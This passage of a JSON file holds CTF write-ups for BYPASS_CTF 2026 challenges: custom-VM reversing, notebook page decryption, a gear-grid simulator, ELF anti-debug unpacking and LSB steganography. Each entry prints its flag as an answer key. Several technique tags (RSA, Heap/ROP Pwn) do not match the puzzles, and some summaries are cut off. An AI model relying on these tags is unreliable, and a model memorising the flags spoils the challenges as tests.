      "Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul",
      "Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc[\"notebook\"][\"salt\"]) page = doc[\"notebook\"][\"pages\"][num - 1] ct =...",
      "VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag:..."
    ],
    "codeSnippet": "# Key derivation & page decryption from jg/chain.py\ndef unwrap_page(doc, num, prev_answer):\n    salt = bytes.fromhex(doc[\"notebook\"][\"salt\"])\n    page = doc[\"notebook\"][\"pages\"][num - 1]\n    ct = base64.b64decode(page[\"body\"])\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + salt).digest()\n    ks = bytearray()\n    ctr = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", num, ctr), hashlib.sha256).digest())\n        ctr += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"]\n    return pt.decode(\"utf-8\")",
    "takeaway": "text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Jackson Gatekeeper"
      }
    ],
    "markdown": "# Jackson Gatekeeper\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, Heap / ROP Pwn\n\n## Challenge Description\n> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instruction\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Reverse Engineering/jackson gatekeeper/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/jackson%20gatekeeper)\n- **Key Artifacts:** `Jackson_Gatekeeper.bin`\n\n## Challenge Overview & Key Insight\nThe control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`.\n\n**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`).\n\n1. Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i\n2. Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul\n3. Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc[\"notebook\"][\"salt\"]) page = doc[\"notebook\"][\"pages\"][num - 1] ct =...\n4. VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag:...\n\n## Key Commands / Script\n```python\n# Key derivation & page decryption from jg/chain.py\ndef unwrap_page(doc, num, prev_answer):\n    salt = bytes.fromhex(doc[\"notebook\"][\"salt\"])\n    page = doc[\"notebook\"][\"pages\"][num - 1]\n    ct = base64.b64decode(page[\"body\"])\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + salt).digest()\n    ks = bytearray()\n    ctr = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", num, ctr), hashlib.sha256).digest())\n        ctr += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"]\n    return pt.decode(\"utf-8\")\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}\n```\n\n## Takeaway\ntext === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/jackson%20gatekeeper",
    "artifactLabel": "artifacts/Reverse Engineering/jackson gatekeeper/",
    "artifactFiles": [
      "Jackson_Gatekeeper.bin"
    ]
  },
  {
    "id": "reverse-engineering-pittsburgh-checkpoint",
    "slug": "pittsburgh-checkpoint",
    "title": "Pittsburgh Checkpoint",
    "category": "Reverse Engineering",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and",
    "objective": "Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations.",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2.",
    "keySteps": [
      "1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd",
      "Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic",
      "Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl",
      "C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the"
    ],
    "codeSnippet": "import hashlib\nimport hmac\nimport json\nimport os\nimport struct\nimport zlib\n\nMASK = 0xFFFF\n\nOPS = [\n    \"MOV\", \"ADD\", \"SUB\", \"XOR\", \"AND\", \"OR\", \"ROL\", \"MUL\",\n    \"LOADI\", \"LOAD\", \"STORE\", \"SWAP\", \"JNZ\", \"CMPLT\", \"ADC\", \"NOT\",\n]\n\n\ndef rol16(val, shift):\n    s = shift % 16\n    return ((val << s) | (val >> (16 - s))) & MASK\n\n\ndef exec_op(op, regs, mem, pc, a, b, c, imm):\n    regs = list(regs)\n    mem = list(mem)\n    next_pc = pc + 1\n    if op == \"MOV\":\n        regs[a] = regs[b]\n    elif op == \"ADD\":\n        regs[a] = (regs[b] + regs[c]) & MASK\n    elif op == \"SUB\":\n        regs[a] = (regs[b] - regs[c]) & MASK\n    elif op == \"XOR\":\n        regs[a] = regs[b] ^ regs[c]\n    elif op == \"AND\":\n        regs[a] = regs[b] & regs[c]\n    elif op == \"OR\":\n        regs[a] = regs[b] | regs[c]\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Pittsburgh Checkpoint"
      }
    ],
    "markdown": "# Pittsburgh Checkpoint\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Reverse Engineering/pittsburgh checkpoint/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/pittsburgh%20checkpoint)\n- **Key Artifacts:** `Pittsburgh_Checkpoint.cvm`\n\n## Challenge Overview & Key Insight\nInside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations.\n\n**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2.\n\n1. 1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd\n2. Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic\n3. Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl\n4. C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the\n\n## Key Commands / Script\n```python\nimport hashlib\nimport hmac\nimport json\nimport os\nimport struct\nimport zlib\n\nMASK = 0xFFFF\n\nOPS = [\n    \"MOV\", \"ADD\", \"SUB\", \"XOR\", \"AND\", \"OR\", \"ROL\", \"MUL\",\n    \"LOADI\", \"LOAD\", \"STORE\", \"SWAP\", \"JNZ\", \"CMPLT\", \"ADC\", \"NOT\",\n]\n\n\ndef rol16(val, shift):\n    s = shift % 16\n    return ((val << s) | (val >> (16 - s))) & MASK\n\n\ndef exec_op(op, regs, mem, pc, a, b, c, imm):\n    regs = list(regs)\n    mem = list(mem)\n    next_pc = pc + 1\n    if op == \"MOV\":\n        regs[a] = regs[b]\n    elif op == \"ADD\":\n        regs[a] = (regs[b] + regs[c]) & MASK\n    elif op == \"SUB\":\n        regs[a] = (regs[b] - regs[c]) & MASK\n    elif op == \"XOR\":\n        regs[a] = regs[b] ^ regs[c]\n    elif op == \"AND\":\n        regs[a] = regs[b] & regs[c]\n    elif op == \"OR\":\n        regs[a] = regs[b] | regs[c]\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}\n```\n\n## Takeaway\n1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/pittsburgh%20checkpoint",
    "artifactLabel": "artifacts/Reverse Engineering/pittsburgh checkpoint/",
    "artifactFiles": [
      "Pittsburgh_Checkpoint.cvm"
    ]
  },
  {
    "id": "reverse-engineering-the-machine-that-never-ran",
    "slug": "the-machine-that-never-ran",
    "title": "The Machine That Never Ran",
    "category": "Reverse Engineering",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but so",
    "objective": "A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down.",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag.",
    "keySteps": [
      "Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon",
      "Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c",
      "C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS"
    ],
    "codeSnippet": "import subprocess\n\ngrid = [\n    \"XLBBXX\",\n    \"XBLLBX\",\n    \"XLXXF.\",\n    \"FXBBFL\",\n    \"XFFX.B\",\n]\n\nstart_rot = [\n    [0,0,0,2,3,1],\n    [2,2,3,2,2,2],\n    [1,2,0,3,2,0],\n    [2,2,3,1,2,3],\n    [3,0,3,3,0,0],\n]\n\nprint(\"Start check:\")\nfor r in range(5):\n    s = \"\".join(\".\" if grid[r][c] == \".\" else str(start_rot[r][c]) for c in range(6))\n    print(s)\n\ndr = [-1, 0, 1, 0]\ndc = [0, 1, 0, -1]\n\ndef ports(ch, r):\n    if ch == 'B':\n        return {(r + 0) & 3, (r + 1) & 3}\n    elif ch == 'L':\n        return {(r + 0) & 3, (r + 2) & 3}\n    elif ch == 'F':\n        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}\n    elif ch == 'X':\n        return {0, 1, 2, 3}\n    return set()\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Machine That Never Ran"
      }
    ],
    "markdown": "# The Machine That Never Ran\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Heap / ROP Pwn\n\n## Challenge Description\n> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but so\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Reverse Engineering/the machine that never ran/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/the%20machine%20that%20never%20ran)\n- **Key Artifacts:** `the-machine`\n\n## Challenge Overview & Key Insight\nA crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down.\n\n**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag.\n\n1. Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon\n2. Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c\n3. C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS\n\n## Key Commands / Script\n```python\nimport subprocess\n\ngrid = [\n    \"XLBBXX\",\n    \"XBLLBX\",\n    \"XLXXF.\",\n    \"FXBBFL\",\n    \"XFFX.B\",\n]\n\nstart_rot = [\n    [0,0,0,2,3,1],\n    [2,2,3,2,2,2],\n    [1,2,0,3,2,0],\n    [2,2,3,1,2,3],\n    [3,0,3,3,0,0],\n]\n\nprint(\"Start check:\")\nfor r in range(5):\n    s = \"\".join(\".\" if grid[r][c] == \".\" else str(start_rot[r][c]) for c in range(6))\n    print(s)\n\ndr = [-1, 0, 1, 0]\ndc = [0, 1, 0, -1]\n\ndef ports(ch, r):\n    if ch == 'B':\n        return {(r + 0) & 3, (r + 1) & 3}\n    elif ch == 'L':\n        return {(r + 0) & 3, (r + 2) & 3}\n    elif ch == 'F':\n        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}\n    elif ch == 'X':\n        return {0, 1, 2, 3}\n    return set()\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}\n```\n\n## Takeaway\n2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/the%20machine%20that%20never%20ran",
    "artifactLabel": "artifacts/Reverse Engineering/the machine that never ran/",
    "artifactFiles": [
      "the-machine"
    ]
  },
  {
    "id": "reverse-engineering-tweaked",
    "slug": "tweaked",
    "title": "Tweaked",
    "category": "Reverse Engineering",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}",
    "techniques": [
      "ELF / Binary RE"
    ],
    "summary": "Approach-First ELF64 Reverse Engineering: .init_array ptrace Anti-Debug Unpacking, Opaque Predicate Decoy Elimination & Bijective S-Box Algebraic Inversion",
    "objective": "Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier...",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140) Registered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis.",
    "keySteps": [
      "Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a",
      "Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching...",
      "Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.",
      "Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace..."
    ],
    "codeSnippet": "",
    "takeaway": "Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Tweaked"
      }
    ],
    "markdown": "# Tweaked\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** ELF / Binary RE\n\n## Challenge Description\n> Approach-First ELF64 Reverse Engineering: .init_array ptrace Anti-Debug Unpacking, Opaque Predicate Decoy Elimination & Bijective S-Box Algebraic Inversion\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nTweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier...\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\n3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140) Registered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis.\n\n1. Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a\n2. Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching...\n3. Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)\n4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.\n5. Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace...\n\n## Verified Flag\n```text\nBYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}\n```\n\n## Takeaway\nPre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.\n"
  },
  {
    "id": "steganography-breath-we-lost",
    "slug": "breath-we-lost",
    "title": "Breath We Lost",
    "category": "Steganography",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{endure_and_survive}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last resea",
    "objective": "The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > \"The vocabulary is not on any single plate. Ignore what the eye can see.",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag.",
    "keySteps": [
      "1. The Breath we lost: Points: 100 Author: 4N5H-007",
      "Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The",
      "Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i",
      "Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1) 255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1) 255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro",
      "C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c"
    ],
    "codeSnippet": "python3 -c \"\n   from PIL import Image\n   import numpy as np\n\n   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]\n   for i, a in enumerate(arrs, 1):\n       rg = np.sum(a[:,:,0] != a[:,:,1])\n       rb = np.sum(a[:,:,0] != a[:,:,2])\n       gb = np.sum(a[:,:,1] != a[:,:,2])\n       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')\n\n   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]\n   for bit in range(8):\n       plane = (xor_all >> bit) & 1\n       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')\n\n   # Save XOR bit 0 image to view\n   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')\n   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')\n   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')\n   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')\n   print('Saved xor_lsb images')\n   \"",
    "takeaway": "1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Breath We Lost"
      }
    ],
    "markdown": "# Breath We Lost\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn\n\n## Challenge Description\n> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last resea\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/Breath We Lost/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Breath%20We%20Lost)\n- **Key Artifacts:** `The_Breath_We_Lost.zip`\n\n## Challenge Overview & Key Insight\nThe quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > \"The vocabulary is not on any single plate. Ignore what the eye can see.\n\n**Recon & Observations:** Analyzed provided Steganography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag.\n\n1. 1. The Breath we lost: Points: 100 Author: 4N5H-007\n2. Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The\n3. Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i\n4. Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1) 255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1) 255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro\n5. C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c\n\n## Key Commands / Script\n```python\npython3 -c \"\n   from PIL import Image\n   import numpy as np\n\n   arrs = 